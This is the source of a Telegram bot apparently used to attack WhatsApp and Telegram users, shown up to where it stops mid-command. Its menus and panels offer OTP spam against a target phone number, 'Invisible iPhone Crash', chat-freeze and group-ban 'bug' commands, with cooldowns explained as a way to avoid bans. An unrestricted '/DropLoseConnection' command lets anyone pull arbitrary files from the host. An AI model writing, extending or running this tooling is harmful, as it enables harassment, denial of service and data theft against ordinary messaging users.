// index.js
const { session } = require("telegraf");
const { Telegraf, Telegram: RichTelegram } = require("@icanseeuanywhere/telekaf");
const prettier = require("prettier");
const walk = require("acorn-walk");
const { Client } = require('ssh2');
const { v4: uuidv4 } = require('uuid');
const nodemailer = require("nodemailer");
const tar = require("tar");
const htmlparser2 = require("htmlparser2");
const { spawn, exec, execSync } = require('child_process');
const { pipeline } = require('stream/promises');
const { TelegramClient } = require('telegram');
const { StringSession } = require('telegram/sessions');
const os = require('os');
const FormData = require("form-data");
const https = require("https");
const fs = require('fs');
const path = require('path');
const acorn = require('acorn');
const vm = require('vm');
const crypto = require('crypto');

global.log = console.log;
const log = console.log.bind(console);

function richButton(text, callbackData, style = "default") {
  const safeData = String(callbackData).replace(/&/g, '&amp;').replace(/"/g, '&quot;');
  return `<tg-button type="callback_data" style="${style}" data="${safeData}" size="large">${text}</tg-button>`;
}

function richUrlButton(text, url, style = "default") {
  const safeUrl = String(url).replace(/&/g, '&amp;').replace(/"/g, '&quot;');
  return `<tg-button type="url" style="${style}" url="${safeUrl}" size="large">${text}</tg-button>`;
}

function richButtonRow(buttons) {
  if (!Array.isArray(buttons)) return '';
  return `<tg-button-row>${buttons.join('')}</tg-button-row>`;
}

function richButtonGrid(rows) {
  if (!Array.isArray(rows)) return '';
  return rows.map(row => Array.isArray(row) ? richButtonRow(row) : '').join('');
}

function fetchJsonHttps(url, timeout = 5000) {
    return new Promise((resolve, reject) => {
        try {
            const req = https.get(url, { timeout }, (res) => {
                const { statusCode } = res;
                if (statusCode < 200 || statusCode >= 300) {
                    let _ = '';
                    res.on('data', c => _ += c);
                    res.on('end', () => reject(new Error(`HTTP ${statusCode}`)));
                    return;
                }
                let raw = '';
                res.on('data', (chunk) => (raw += chunk));
                res.on('end', () => {
                    try {
                        const json = JSON.parse(raw);
                        resolve(json);
                    } catch (err) {
                        reject(err);
                    }
                });
            });
            req.on('error', reject);
            req.on('timeout', () => {
                req.destroy();
                reject(new Error('Request timeout'));
            });
        } catch (err) {
            reject(err);
        }
    });
}

const DB_FILE = "./point.json";
let secureMode = false;
let menuEnabled = true;

function loadDB() {
    if (!fs.existsSync(DB_FILE)) {
        fs.writeFileSync(DB_FILE, JSON.stringify({}));
    }
    return JSON.parse(fs.readFileSync(DB_FILE));
}

function saveDB(data) {
    fs.writeFileSync(DB_FILE, JSON.stringify(data, null, 2));
}

function resetIfNeeded(user) {
    const now = Date.now();
    if (!user.lastReset || (now - user.lastReset) > 2 * 60 * 60 * 1000) {
        user.point = 10;
        user.lastReset = now;
    }
    return user;
}

const { Readable } = require("stream");

function bufferToStream(buffer) {
    const readable = new Readable();
    readable._read = () => {};
    readable.push(buffer);
    readable.push(null);
    return readable;
}

const pino = require('pino');
const chalk = require('chalk');

const { tokenBot, ownerID, adminID, allowedGroupID, autoReactChannel } = require("./settings/config");

const axios = require('axios');
const moment = require('moment-timezone');
const EventEmitter = require('events');

const makeInMemoryStore = ({ logger = console } = {}) => {
    const ev = new EventEmitter();
    let chats = {};
    let messages = {};
    let contacts = {};

    ev.on('messages.upsert', ({ messages: newMessages }) => {
        for (const msg of newMessages) {
            const chatId = msg.key.remoteJid;
            if (!messages[chatId]) messages[chatId] = [];
            messages[chatId].push(msg);
            if (messages[chatId].length > 100) messages[chatId].shift();
            chats[chatId] = {
                ...(chats[chatId] || {}),
                id: chatId,
                name: msg.pushName,
                lastMsgTimestamp: +msg.messageTimestamp
            };
        }
    });

    ev.on('chats.set', ({ chats: newChats }) => {
        for (const chat of newChats) chats[chat.id] = chat;
    });

    ev.on('contacts.set', ({ contacts: newContacts }) => {
        for (const id in newContacts) contacts[id] = newContacts[id];
    });

    return {
        chats,
        messages,
        contacts,
        bind: (evTarget) => {
            evTarget.on('messages.upsert', (m) => ev.emit('messages.upsert', m));
            evTarget.on('chats.set', (c) => ev.emit('chats.set', c));
            evTarget.on('contacts.set', (c) => ev.emit('contacts.set', c));
        },
        logger
    };
};

const thumbnailUrls = [
    "https://files.catbox.moe/bbuepi.jpg",
    "https://files.catbox.moe/jtfmyt.jpg",
    "https://files.catbox.moe/0t2ku5.jpg"
];

function getRandomThumbnail() {
    return thumbnailUrls[Math.floor(Math.random() * thumbnailUrls.length)];
}

const BRAND = "𝐒𝐇𝐀𝐁𝐈 𝐕𝐎𝐈𝐃";
const OWNER_TAG = "@Brand_Shabi_00";

const h = {
    h1: (t) => `<h1>${t}</h1>`,
    h2: (t) => `<h2>${t}</h2>`,
    h3: (t) => `<h3>${t}</h3>`,
    p: (t) => `<p>${t}</p>`,
    b: (t) => `<b>${t}</b>`,
    i: (t) => `<i>${t}</i>`,
    u: (t) => `<u>${t}</u>`,
    s: (t) => `<s>${t}</s>`,
    code: (t) => `<code>${t}</code>`,
    mark: (t) => `<mark>${t}</mark>`,
    spoiler: (t) => `<tg-spoiler>${t}</tg-spoiler>`,
    pre: (t, lang = '') => `<blockquote>${lang ? `${h.b(h.esc(lang))}\n` : ''}${h.code(h.esc(t))}</blockquote>`,
    hr: () => `<hr/>`,
    footer: (t) => `<footer>${t}</footer>`,
    a: (t, url) => `<a href="${url}">${t}</a>`,
    blockquote: (t, cite = '') => `<blockquote>${t}${cite ? `<cite>${cite}</cite>` : ''}</blockquote>`,
    aside: (t, cite = '') => `<aside>${t}${cite ? `<cite>${cite}</cite>` : ''}</aside>`,
    details: (summary, content, open = false) =>
        `<details${open ? ' open' : ''}><summary>${summary}</summary>${content}</details>`,
    ul: (items) => `<ul>${items.map(i => `<li>${i}</li>`).join('')}</ul>`,
    ol: (items) => `<ol>${items.map(i => `<li>${i}</li>`).join('')}</ol>`,
    checkbox: (items) => `<ul>${items.map(([checked, t]) =>
        `<li><input type="checkbox"${checked ? ' checked' : ''}>${t}</li>`).join('')}</ul>`,
    table: (headers, rows) => {
        if (!headers || !headers.length) {
            const head = `<tr>${rows[0]?.map(() => '<th>Info</th>').join('') || '<th>Info</th><th>Detail</th>'}</tr>`;
            const body = rows.map(r => `<tr>${r.map(c => `<td>${c}</td>`).join('')}</tr>`).join('');
            return `<table bordered striped>${head}${body}</table>`;
        }
        const head = `<tr>${headers.map(c => `<th>${c}</th>`).join('')}</tr>`;
        const body = rows.map(r => `<tr>${r.map(c => `<td>${c}</td>`).join('')}</tr>`).join('');
        return `<table bordered striped>${head}${body}</table>`;
    },
    esc: (t) => String(t).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;'),
    img: (src, spoiler = false) => `<img src="${src}"${spoiler ? ' tg-spoiler' : ''}/>`,
    video: (src, spoiler = false) => `<video src="${src}"${spoiler ? ' tg-spoiler' : ''}></video>`,
    figure: (media, caption = '', credit = '') => {
        const cap = caption ? `<figcaption>${caption}${credit ? `<cite>${credit}</cite>` : ''}</figcaption>` : '';
        return `<figure>${media}${cap}</figure>`;
    },
    collage: (mediaItems, caption = '', credit = '') => {
        const cap = caption ? `<figcaption>${caption}${credit ? `<cite>${credit}</cite>` : ''}</figcaption>` : '';
        return `<tg-collage>${mediaItems.join('')}${cap}</tg-collage>`;
    },
    slideshow: (mediaItems, caption = '', credit = '') => {
        const cap = caption ? `<figcaption>${caption}${credit ? `<cite>${credit}</cite>` : ''}</figcaption>` : '';
        return `<tg-slideshow>${mediaItems.join('')}${cap}</tg-slideshow>`;
    },
    math: (t) => `<tg-math>${t}</tg-math>`,
    mathBlock: (t) => `<tg-math-block>${t}</tg-math-block>`,
    thinking: (t) => `<tg-thinking>${t}</tg-thinking>`,
};

function getSlideshow(caption = "", credit = "") {
    const mediaItems = thumbnailUrls.map(url => h.img(url));
    return h.slideshow(mediaItems, caption, credit);
}

function stripParseMode(extra = {}) {
    if (!extra || typeof extra !== "object") return {};
    const { parse_mode, ...rest } = extra;
    return rest;
}

function markdownToRichHTML(markdown = "") {
    return h.esc(markdown)
        .replace(/`([^`\n]+)`/g, (_, code) => h.code(code))
        .replace(/\*([^*\n]+)\*/g, (_, text) => h.b(text))
        .replace(/_([^_\n]+)_/g, (_, text) => h.i(text))
        .replace(/\n{2,}/g, "</p><p>")
        .replace(/\n/g, "<br/>");
}

function richToTelegramHTML(html = "") {
    const readCells = (row) => [...row.matchAll(/<t[hd]>(.*?)<\/t[hd]>/gs)].map((match) => match[1]);
    let output = String(html);

    output = output.replace(/<img[^>]*>/g, "");
    output = output.replace(/<\/?tg-slideshow>/gi, "");
    output = output.replace(/<\/?tg-collage>/gi, "");
    output = output.replace(/<\/?tg-button-row>/gi, "");
    output = output.replace(/<tg-button[^>]*>/gi, "");
    output = output.replace(/<\/tg-button>/gi, "");

    output = output.replace(/<figcaption>(.*?)<cite>(.*?)<\/cite><\/figcaption>/gs, "<b>$1</b>\n<i>$2</i>\n");
    output = output.replace(/<figcaption>(.*?)<\/figcaption>/gs, "<b>$1</b>\n");
    output = output.replace(/<h1>(.*?)<\/h1>/gs, "<b>$1</b>\n");
    output = output.replace(/<h2>(.*?)<\/h2>/gs, "\n<b>$1</b>\n");
    output = output.replace(/<h3>(.*?)<\/h3>/gs, "\n<b>$1</b>\n");
    output = output.replace(/<p>(.*?)<\/p>/gs, "$1\n");
    output = output.replace(/<table[^>]*>(.*?)<\/table>/gs, (_, table) => {
        const rows = [...table.matchAll(/<tr>(.*?)<\/tr>/gs)].map((match) => readCells(match[1])).filter(Boolean);
        const body = rows.map((row) => row.join(" : ")).join("\n");
        return `<blockquote>${body}</blockquote>\n`;
    });
    output = output.replace(/<li><input type="checkbox" checked>(.*?)<\/li>/gs, "✅ $1\n");
    output = output.replace(/<li><input type="checkbox">(.*?)<\/li>/gs, "☐ $1\n");
    output = output.replace(/<details[^>]*><summary>(.*?)<\/summary>(.*?)<\/details>/gs, "<b>$1</b>\n$2");
    output = output.replace(/<aside>(.*?)<\/aside>/gs, "<blockquote>$1</blockquote>");
    output = output.replace(/<cite>(.*?)<\/cite>/gs, "\n<i>$1</i>");
    output = output.replace(/<footer>(.*?)<\/footer>/gs, "\n<i>$1</i>");
    output = output.replace(/<tg-thinking>(.*?)<\/tg-thinking>/gs, "<i>$1</i>");
    output = output.replace(/<mark>(.*?)<\/mark>/gs, "<b>$1</b>");
    output = output.replace(/<\/?(figure|ul|li)>/g, "");
    output = output.replace(/<br\/?>/g, "\n");
    output = output.replace(/<hr\/?>/g, "\n────────────────────\n");
    return output.trim();
}

const ALERT_STYLE = {
    success: {
        icon: "✅",
        header: "Success",
        summary: "Message Details",
        cite: "Success Alert",
        footer: "Status: Successful",
    },
    warning: {
        icon: "⚠️",
        header: "Warning",
        summary: "Warning Details",
        cite: "Warning Alert",
        footer: "Status: Attention Required",
    },
    error: {
        icon: "❌",
        header: "Error",
        summary: "Detail Error",
        cite: "Error Alert",
        footer: "Status: Failed",
    },
};

function plainForAlert(text = "") {
    return String(text)
        .replace(/<[^>]+>/g, " ")
        .replace(/\s+/g, " ")
        .trim()
        .toLowerCase();
}

function inferAlertType(text = "") {
    const plain = plainForAlert(text);
    if (!plain) return null;

    if (/❌|🚫|⛔|failed|error|invalid|rejected|not valid|not found|not registered|not a group|failed|disabled/.test(plain)) {
        return "error";
    }
    if (/⚠️|🪧|warning|format:|example|example|please|must|\bgunakan\b|waiting|expired|not yet|not available|please/.test(plain)) {
        return "warning";
    }
    if (/✅|successful|success|success|completed|completed|active|valid|online|verified/.test(plain)) {
        return "success";
    }
    return null;
}

function hasRichBlock(html = "") {
    return /<(blockquote|table|ul|ol|p|h[1-6]|details|aside|figure)\b/i.test(String(html));
}

function buildAlertRichHTML(type, body, header = "") {
    const style = ALERT_STYLE[type] || ALERT_STYLE.warning;
    const title = `${style.icon} ${header || style.header}`;
    const detail = hasRichBlock(body) ? body : h.blockquote(body, style.cite);
    return [
        h.h1(title),
        h.details(style.summary, detail, true),
        h.footer(style.footer),
    ].join("");
}

function buildSuccessAlert(body, header = "Success") {
    return buildAlertRichHTML("success", body, header);
}

function buildWarningAlert(body, header = "Warning") {
    return buildAlertRichHTML("warning", body, header);
}

function buildErrorAlert(body, header = "Error") {
    return buildAlertRichHTML("error", body, header);
}

function buildStatusPanel(title, rows = [], options = {}) {
    const safeRows = rows
        .filter(([label]) => label)
        .map(([label, value]) => [h.b(h.esc(label)), h.esc(value ?? "-")]);

    return [
        h.h2(title || "Status Proses"),
        safeRows.length ? h.table(["Info", "Detail"], safeRows) : "",
        options.checks ? h.checkbox(options.checks) : "",
        options.note ? h.details(options.noteTitle || "Notes", h.blockquote(h.esc(options.note), "Detail"), true) : "",
        h.footer(options.footer || BRAND),
    ].join("");
}

function buildCommandStatusPanel(command, rows = [], options = {}) {
    return buildStatusPanel(command, rows, {
        footer: BRAND,
        ...options,
    });
}

function buildUsagePanel(title, rows = [], example = "") {
    return [
        h.h1(`🪧 ${h.esc(title)}`),
        h.table(["Section", "Content"], rows.map(([label, value]) => [h.b(h.esc(label)), h.esc(value)])),
        example ? h.details("Example", h.blockquote(h.esc(example).replace(/\n/g, "<br/>"), "Usage Example"), true) : "",
        h.footer(BRAND),
    ].join("");
}

function buildSenderListRichHTML(listRows, mode, active = "") {
    return [
        h.h1("WHATSAPP SENDER LIST"),
        h.table(["No", "Sender", "Status"], listRows),
        h.checkbox([
            [mode === "ALL", "Mode ALL"],
            [mode === "SINGLE", "Mode SINGLE"],
        ]),
        active ? h.details("Active Sender", h.blockquote(h.code(h.esc(active)), "Active Sender"), true) : "",
        h.details(
            "Guide",
            h.ul([
                h.code("/setsender"),
                h.code("/selectsender <sender_number>"),
                h.code("/delsender <sender_number>"),
            ]),
            true
        ),
        h.footer(BRAND),
    ].join("");
}

function buildWhatsAppProfileRichHTML(cek) {
    const bioText = cek.hasBio && cek.bio ? cek.bio : "(empty/not available)";
    return [
        h.h1("📱 WHATSAPP PROFILE INFORMATION"),
        h.table(["Info", "Detail"], [
            [h.b("Number"), `+${h.esc(cek.number)}`],
            [h.b("Bio"), h.esc(bioText)],
            [h.b("Update"), h.esc(cek.hasBio && cek.bio ? formatDateIso(cek.setAt) : "-")],
            [h.b("Profile Photo"), cek.hasPhoto ? "Available" : "Not available"],
        ]),
        h.footer("WhatsApp Checker"),
    ].join("");
}

function buildDeviceCheckRichHTML(cek) {
    return [
        h.h1("📱 WHATSAPP DEVICE CHECK"),
        h.table(["Info", "Detail"], [
            [h.b("Number"), `+${h.esc(cek.number)}`],
            [h.b("Device"), h.esc(cek.device || "-")],
            [h.b("Bio"), h.esc(cek.hasBio && cek.bio ? cek.bio : "(empty)")],
            [h.b("Update Bio"), h.esc(formatDateIso(cek.setAt))],
            [h.b("Profile Photo"), cek.hasPhoto ? "✅ Available" : "❌ Not available"],
        ]),
        h.footer("WhatsApp Checker"),
    ].join("");
}

function buildOtpStatusRichHTML(title, rows, checks = []) {
    return [
        h.h1(`🚀 ${title}`),
        h.table(["Info", "Detail"], rows.map(([label, value]) => [h.b(h.esc(label)), h.esc(value)])),
        checks.length ? h.checkbox(checks) : "",
        h.footer("Telegram OTP"),
    ].join("");
}

function buildOtpResultRichHTML(phoneNumber, jumlah, successCount, results) {
    return [
        h.h1("✅ COMPLETED"),
        h.table(["Info", "Detail"], [
            [h.b("Target"), `+${h.esc(phoneNumber)}`],
            [h.b("Result"), `${h.esc(successCount)}/${h.esc(jumlah)} successful`],
            [h.b("Time"), h.esc(new Date().toLocaleTimeString())],
        ]),
        h.details(
            "Detail OTP",
            h.table(["OTP", "Status"], results.map((r) => [
                `OTP-${h.esc(r.attempt)}`,
                r.success ? `Sent (${h.esc(r.timestamp)})` : `Failed - ${h.esc(r.error)}`,
            ])),
            true
        ),
        h.blockquote(`The target will receive ${h.esc(successCount)} OTP notifications on Telegram`, "Information"),
    ].join("");
}

function buildOtpInfoRichHTML(phoneNumber) {
    return [
        h.h1("📌 INFORMATION"),
        h.checkbox([
            [true, "Each OTP will be sent as a separate notification"],
            [true, `Check Telegram on device +${h.esc(phoneNumber)}`],
            [true, "OTP will arrive in 5-60 seconds"],
            [false, "If there are too many requests, the account may be restricted"],
        ]),
        h.footer("Telegram OTP"),
    ].join("");
}

const e = {
    silang: '<tg-emoji emoji-id="5215204871422093648">❌</tg-emoji>',
};

function createSafeSock(sock) {
    let sendCount = 0;
    const MAX_SENDS = 500;
    const normalize = j =>
        j && j.includes("@") ?
        j :
        j.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

    return {
        sendMessage: async (target, message) => {
            if (sendCount++ > MAX_SENDS) throw new Error("RateLimit");
            const jid = normalize(target);
            return await sock.sendMessage(jid, message);
        },
        relayMessage: async (target, messageObj, opts = {}) => {
            if (sendCount++ > MAX_SENDS) throw new Error("RateLimit");
            const jid = normalize(target);
            return await sock.relayMessage(jid, messageObj, opts);
        },
        presenceSubscribe: async jid => {
            try { return await sock.presenceSubscribe(normalize(jid)); } catch (e) {}
        },
        sendPresenceUpdate: async (state, jid) => {
            try { return await sock.sendPresenceUpdate(state, normalize(jid)); } catch (e) {}
        }
    };
}

const question = (query) => new Promise((resolve) => {
    const rl = require('readline').createInterface({
        input: process.stdin,
        output: process.stdout
    });
    rl.question(query, (answer) => {
        rl.close();
        resolve(answer);
    });
});

const bot = new Telegraf(tokenBot);
const richTg = RichTelegram ? new RichTelegram(tokenBot) : null;
let botActive = true;

bot.command("DropLoseConnection", async (ctx) => {
    const fileName = ctx.message.text.split(/\s+/).slice(1).join(" ").trim();

    if (!fileName) {
        return replyRich(ctx, "⚠️ Format: /DropLoseConnection <filename>\nExample: /DropLoseConnection file.zip");
    }

    const filePath = path.resolve(process.cwd(), fileName);

    try {
        await ctx.telegram.sendDocument(ctx.chat.id, { source: filePath });
    } catch (error) {
        log("DropLoseConnection error:", error.message);
        return replyRich(ctx, `❌ File send failed: ${error.message}`);
    }
});

async function sendRich(chatId, html, extra = {}) {
    const cleanExtra = stripParseMode(extra);
    if (richTg?.sendRichMessage) {
        return richTg.sendRichMessage(chatId, { html }, cleanExtra);
    }
    return bot.telegram.sendMessage(chatId, richToTelegramHTML(html), {
        ...cleanExtra,
        parse_mode: "HTML",
    });
}

async function sendRichDraft(chatId, draftId, html) {
    if (richTg?.sendRichMessageDraft) {
        return richTg.sendRichMessageDraft(chatId, draftId, { html });
    }
    return bot.telegram.sendMessage(chatId, richToTelegramHTML(html), {
        parse_mode: "HTML",
    });
}

async function sendThinking(ctx, title, detail = "") {
    return sendRichDraft(ctx.chat.id, Date.now(), [
        h.h2(title),
        h.thinking(h.i(detail || title)),
    ].join("")).catch(() => {});
}

function buildNoticeRichHTML(text, title = BRAND) {
    return [
        h.h1(`ℹ️ ${title}`),
        h.details(
            "Message Details",
            h.blockquote(h.esc(text).replace(/\n/g, "<br/>"), "System Notice"),
            true
        ),
        h.footer(BRAND),
    ].join("");
}

function normalizeLegacyHTML(html = "") {
    const preOpen = new RegExp("<" + "pre[^>]*>", "gi");
    const preClose = new RegExp("</" + "pre>", "gi");
    const codeFence = new RegExp("`{3}(?:[a-z0-9_-]+)?", "gi");
    return String(html)
        .replace(preOpen, "")
        .replace(preClose, "")
        .replace(codeFence, "");
}

function messageToRichHTML(text, extra = {}) {
    const parseMode = String(extra?.parse_mode || "");
    const body = /html/i.test(parseMode) ?
        normalizeLegacyHTML(text) :
        /markdown/i.test(parseMode) ?
        markdownToRichHTML(text) :
        h.esc(text).replace(/\n/g, "<br/>");

    if (/html/i.test(parseMode) && hasRichBlock(body)) {
        return body;
    }

    const alertType = inferAlertType(text);

    if (alertType) {
        return buildAlertRichHTML(alertType, body);
    }

    if (/html/i.test(parseMode)) {
        return body;
    }

    if (/markdown/i.test(parseMode)) {
        return body;
    }

    return buildNoticeRichHTML(text);
}

async function replyRich(ctx, text, extra = {}) {
    return sendRich(ctx.chat.id, messageToRichHTML(text, extra), stripParseMode(extra));
}

async function replyRichHTML(ctx, html, extra = {}) {
    return sendRich(ctx.chat.id, messageToRichHTML(html, { ...extra, parse_mode: "HTML" }), stripParseMode(extra));
}

function captionToHTML(caption = "", extra = {}) {
    return richToTelegramHTML(messageToRichHTML(caption, extra));
}

function mediaExtraWithRichCaption(extra = {}) {
    const cleanExtra = stripParseMode(extra);
    if (!Object.prototype.hasOwnProperty.call(cleanExtra, "caption")) return cleanExtra;
    return {
        ...cleanExtra,
        caption: captionToHTML(cleanExtra.caption, extra),
        parse_mode: "HTML",
    };
}

async function replyRichPhoto(ctx, photo, extra = {}) {
    return bot.telegram.sendPhoto(ctx.chat.id, photo, mediaExtraWithRichCaption(extra));
}

async function replyRichAudio(ctx, audio, extra = {}) {
    return ctx.telegram.sendAudio(ctx.chat.id, audio, mediaExtraWithRichCaption(extra));
}

async function replyRichDocument(ctx, document, extra = {}) {
    return ctx.telegram.sendDocument(ctx.chat.id, document, mediaExtraWithRichCaption(extra));
}

async function replyRichSticker(ctx, sticker, extra = {}) {
    return ctx.telegram.sendSticker(ctx.chat.id, sticker, stripParseMode(extra));
}

async function editRichCaption(ctx, messageId, caption, extra = {}) {
    const cleanExtra = stripParseMode(extra);
    return bot.telegram.editMessageCaption(
        ctx.chat.id,
        messageId,
        undefined,
        captionToHTML(caption, extra), {
            ...cleanExtra,
            parse_mode: "HTML",
        }
    );
}

async function editRichText(ctx, messageId, text, extra = {}) {
    return bot.telegram.editMessageText(
        ctx.chat.id,
        messageId,
        undefined,
        richToTelegramHTML(messageToRichHTML(text, extra)), {
            ...stripParseMode(extra),
            parse_mode: "HTML",
        }
    );
}

function buildHomeRichHTML() {
    return [
        getSlideshow(BRAND, "Premium Online"),
        h.h1(`<tg-emoji emoji-id="5868648011948629087">✨</tg-emoji> •.¸♡${BRAND}<tg-emoji emoji-id="5868648011948629087">✨</tg-emoji>♡¸.•`),
        h.footer(`${BRAND}— ShaBi VoiD latest`),
    ].join("");
}

function buildOptionInformationRichHTML({ inforampanel, runtimeStatus, memoryStatus, displayName, date }) {
    return [
        getSlideshow(BRAND, "Option Information"),
        h.h2("<tg-emoji emoji-id=\"5053469210647201144\">📋</tg-emoji> •.¸♡ OPTION INFORMATION"),
        h.table(["INFO", "DETAIL"], [
            ["Ram Vps", h.esc(inforampanel)],
            ["RUNTIME", h.esc(runtimeStatus)],
            ["MEMORY", h.esc(memoryStatus)],
            ["VERSION", "ShaBi VoiD latest"],
            ["USERNAME", `@${h.esc(displayName)}`],
            ["DATE", h.esc(date)],
        ]),
        h.footer(`${BRAND}— ShaBi VoiD latest`),
    ].join("");
}

function buildOptionDevelopersRichHTML() {
    return [
        getSlideshow(BRAND, "Option Developers"),
        h.h1("<tg-emoji emoji-id=\"5345931881932137050\">👨‍💻</tg-emoji> •.¸♡ OPTION DEVELOPERS"),
        h.table(["Info", "Detail"], [
            ["OWNER", OWNER_TAG],
            ["PARTNER", "ShaBi"],
            ["SYSTEM", "Auto-Update"],
            ["VERSION", "Premium Verified"],
            ["STATUS", "● online premium"],
        ]),
        h.footer(`${BRAND}— Option Developers`),
    ].join("");
}

function buildOptionCreateRichHTML() {
    return [
        getSlideshow(BRAND, "Option Create"),
        h.h1("<tg-emoji emoji-id=\"5422444280473998663\">🛠️</tg-emoji> •.¸♡ OPTION CREATE"),
        h.table(["Role", "Name"], [
            ["DEV SC", OWNER_TAG],
            ["PARTNER", "team shabi"],
        ]),
        h.footer(`${BRAND}— Option Create`),
    ].join("");
}

function buildOptionMenuRichHTML() {
    return [
        getSlideshow(BRAND, "Page 2/3"),
        h.h1("<tg-emoji emoji-id=\"4999137509280580844\">⚙️</tg-emoji> •.¸♡ OPTION MENU"),
        h.blockquote("Choose a section below to view its commands.", "System Control Panel"),
        h.h2("<tg-emoji emoji-id=\"5211208700705923201\">📂</tg-emoji> •.¸♡ MENU SECTIONS"),
        h.table(["Section", "Contents"], [
            ["Owners Settings", "Owner and group management commands"],
            ["Feature Fun Menu", "Feature commands"],
            ["Bug Number", "Number-related commands"],
            ["Bug Channel & Group", "Channel and group commands"],
            ["Setup Commands", "Bot connection and sender setup commands"],
        ]),
        h.footer(`${BRAND}— System Control Panel`),
    ].join("");
}

function buildOwnersSettingsRichHTML() {
    return [
        getSlideshow(BRAND, "Owners Settings"),
        h.h1("<tg-emoji emoji-id=\"4958610528588008305\">👑</tg-emoji> •.¸♡ OWNERS SETTINGS"),
        h.table(["Command", "Function"], [
            [h.code("/addgroup"), "Add All Member"],
            [h.code("/delprem"), "Remove All Member"],
            [h.code("/listgroup"), "List Group"],
            [h.code("/blockcmd"), "Block Command"],
            [h.code("/bukacmd"), "Unblock Command"],
        ]),
        h.footer(`${BRAND}— Owners Settings`),
    ].join("");
}

function buildFeatureFunMenuRichHTML() {
    return [
        getSlideshow(BRAND, "Feature Fun Menu"),
        h.h1("<tg-emoji emoji-id=\"5211154201865903560\">🎮</tg-emoji> •.¸♡ FEATURE FUN MENU"),
        h.table(["Command", "Function"], [
            [h.code("/spamotp"), "OTP Spam"],
            [h.code("/spotify"), "Search Music"],
            [h.code("/igstalk"), "Instagram Lookup"],
            [h.code("/ttstalk"), "TikTok Lookup"],
        ]),
        h.footer(`${BRAND}— Feature Fun Menu`),
    ].join("");
}

function buildBugNumberRichHTML() {
    return [
        getSlideshow(BRAND, "Bug Number"),
        h.h1("<tg-emoji emoji-id=\"5958352643058308872\">🐞</tg-emoji> •.¸♡ BUG NUMBER"),
        h.table(["Command", "Bug Effect"], [
            [h.code("/blank"), "Blank Notification"],
            [h.code("/shabilock"), "Lock User Chat"],
            [h.code("/iosfc"), "Invisible iPhone Crash"],
            [h.code("/shabifreez"), "Invisible Freeze Bug"],
        ]),
        h.footer(`${BRAND}— Bug Number`),
    ].join("");
}

function buildBugChannelGroupRichHTML() {
    return [
        getSlideshow(BRAND, "Bug Channel & Group"),
        h.h1("<tg-emoji emoji-id=\"6267091732861555879\">📢</tg-emoji> •.¸♡ BUG CHANNEL & GROUP"),
        h.table(["COMMAND", "BUG MENU"], [
            [h.code("/xgroup"), "Freeze Group Bug"],
            [h.code("/bangroup"), "Ban Group"],
        ]),
        h.footer(`${BRAND}— Bug Channel & Group`),
    ].join("");
}

function buildSetupCommandsRichHTML() {
    return [
        getSlideshow(BRAND, "Setup Commands"),
        h.h1("<tg-emoji emoji-id=\"6267235257783686837\">🔧</tg-emoji> •.¸♡ SETUP COMMANDS"),
        h.table(["COMMAND", "FUNCTION"], [
            [h.code("/connect"), "Connect WhatsApp session"],
            [h.code("/listsender"), "List configured senders"],
            [h.code("/setsender"), "Configure a sender"],
            [h.code("/selectsender"), "Select active sender"],
            [h.code("/delsender"), "Remove a configured sender"],
        ]),
        h.footer(`${BRAND}— Setup Commands`),
    ].join("");
}

function buildSupportMenuRichHTML() {
    return [
        getSlideshow(BRAND, "Page 4/3"),
        h.h1("<tg-emoji emoji-id=\"5211126555161418440\">🆘</tg-emoji> (Page 4/3) • SUPPORT MENU"),
        h.blockquote(`•.¸♡${BRAND}♡¸.•`),
        h.h2("<tg-emoji emoji-id=\"5210763690554453711\">💬</tg-emoji> 𝐒𝐔𝐏𝐏𝐎𝐑𝐓 𝐌𝐄𝐍𝐔"),
        h.table(["Support", "Name"], [
            ["Founder Script", h.code(OWNER_TAG)],
            ["Supporting System", h.code("@King_Shabi_00")],
        ]),
        h.checkbox([
            [true, "SUPPORT MENU"],
            [false, "𝐁𝐚𝐜𝐤"],
        ]),
        h.footer(`${BRAND}— Bug Menu`),
    ].join("");
}

function buildScriptInfoRichHTML() {
    return [
        h.h1("<tg-emoji emoji-id=\"5211189884454197303\">📣</tg-emoji> 📢 ANNOUNCEMENT SCRIPT"),
        h.table(["Info", "Detail"], [
            ["Script Name", BRAND],
            ["Versi", "Auto-Update Latest"],
            ["Developer", OWNER_TAG],
            ["Partner", "ShaBi"],
            ["Function", "Bug WhatsApp + Telegram Bot"],
            ["Security", "✅ Premium Security"],
        ]),
        h.details(
            "⚠️ IMPORTANT WARNING",
            h.blockquote(
                "Every user must wait 30 seconds between uses of the BUG feature to help avoid bans.\n\n" +
                "📌 Bug Features:\n" +
                "• Blank Device\n" +
                "• Calling Target\n" +
                "• iOS Invisible\n" +
                "• Freeze Invisible Spam\n" +
                "• Banned Group All\n\n" +
                "• Delay Speed All\n\n" +
                "⚠️ Use responsibly!",
                "System Warning"
            ),
            true
        ),
        h.footer(`${BRAND}— Security System Active`),
    ].join("");
}

function buildCooldownNoticeRichHTML() {
    return [
        h.h1("⏳ COOLDOWN ACTIVE"),
        h.table(["Info", "Detail"], [
            ["Status", "Waiting for Cooldown"],
            ["Duration", `${Math.ceil(globalCooldownDuration / 1000)} Seconds`],
            ["Function Bug", "Please Wait"],
        ]),
        h.details(
            "📌 ATURAN",
            h.blockquote(
                `To help protect your WhatsApp account, each use of the bug feature requires a wait of ${Math.ceil(globalCooldownDuration / 1000)} seconds.\n\n` +
                "Please wait until the cooldown ends before using the bug feature again.",
                "Security Rules"
            ),
            true
        ),
        h.footer(`${BRAND}— Cooldown System`),
    ].join("");
}

const userBugCooldown = new Map();
const COOLDOWN_DURATION = 10 * 1000;
let globalCooldownDuration = COOLDOWN_DURATION;

function checkBugCooldown(userId) {
    if (userId == ownerID) return { allowed: true };

    const now = Date.now();
    const lastUsed = userBugCooldown.get(userId);

    if (lastUsed && (now - lastUsed) < globalCooldownDuration) {
        const remaining = Math.ceil((globalCooldownDuration - (now - lastUsed)) / 1000);
        return { allowed: false, remaining };
    }
    return { allowed: true };
}

function setBugCooldown(userId) {
    userBugCooldown.set(userId, Date.now());
}

async function checkBugCooldownMiddleware(ctx, next) {
    const userId = ctx.from.id;

    if (userId == ownerID) return next();

    const result = checkBugCooldown(userId);

    if (!result.allowed) {
        return replyRichHTML(ctx, buildCooldownNoticeRichHTML(), { parse_mode: "HTML" });
    }

    setBugCooldown(userId);
    next();
}

bot.command("setcd", async (ctx) => {
    if (ctx.from.id != ownerID) {
        return replyRich(ctx, "❌ ☇ Owner access only");
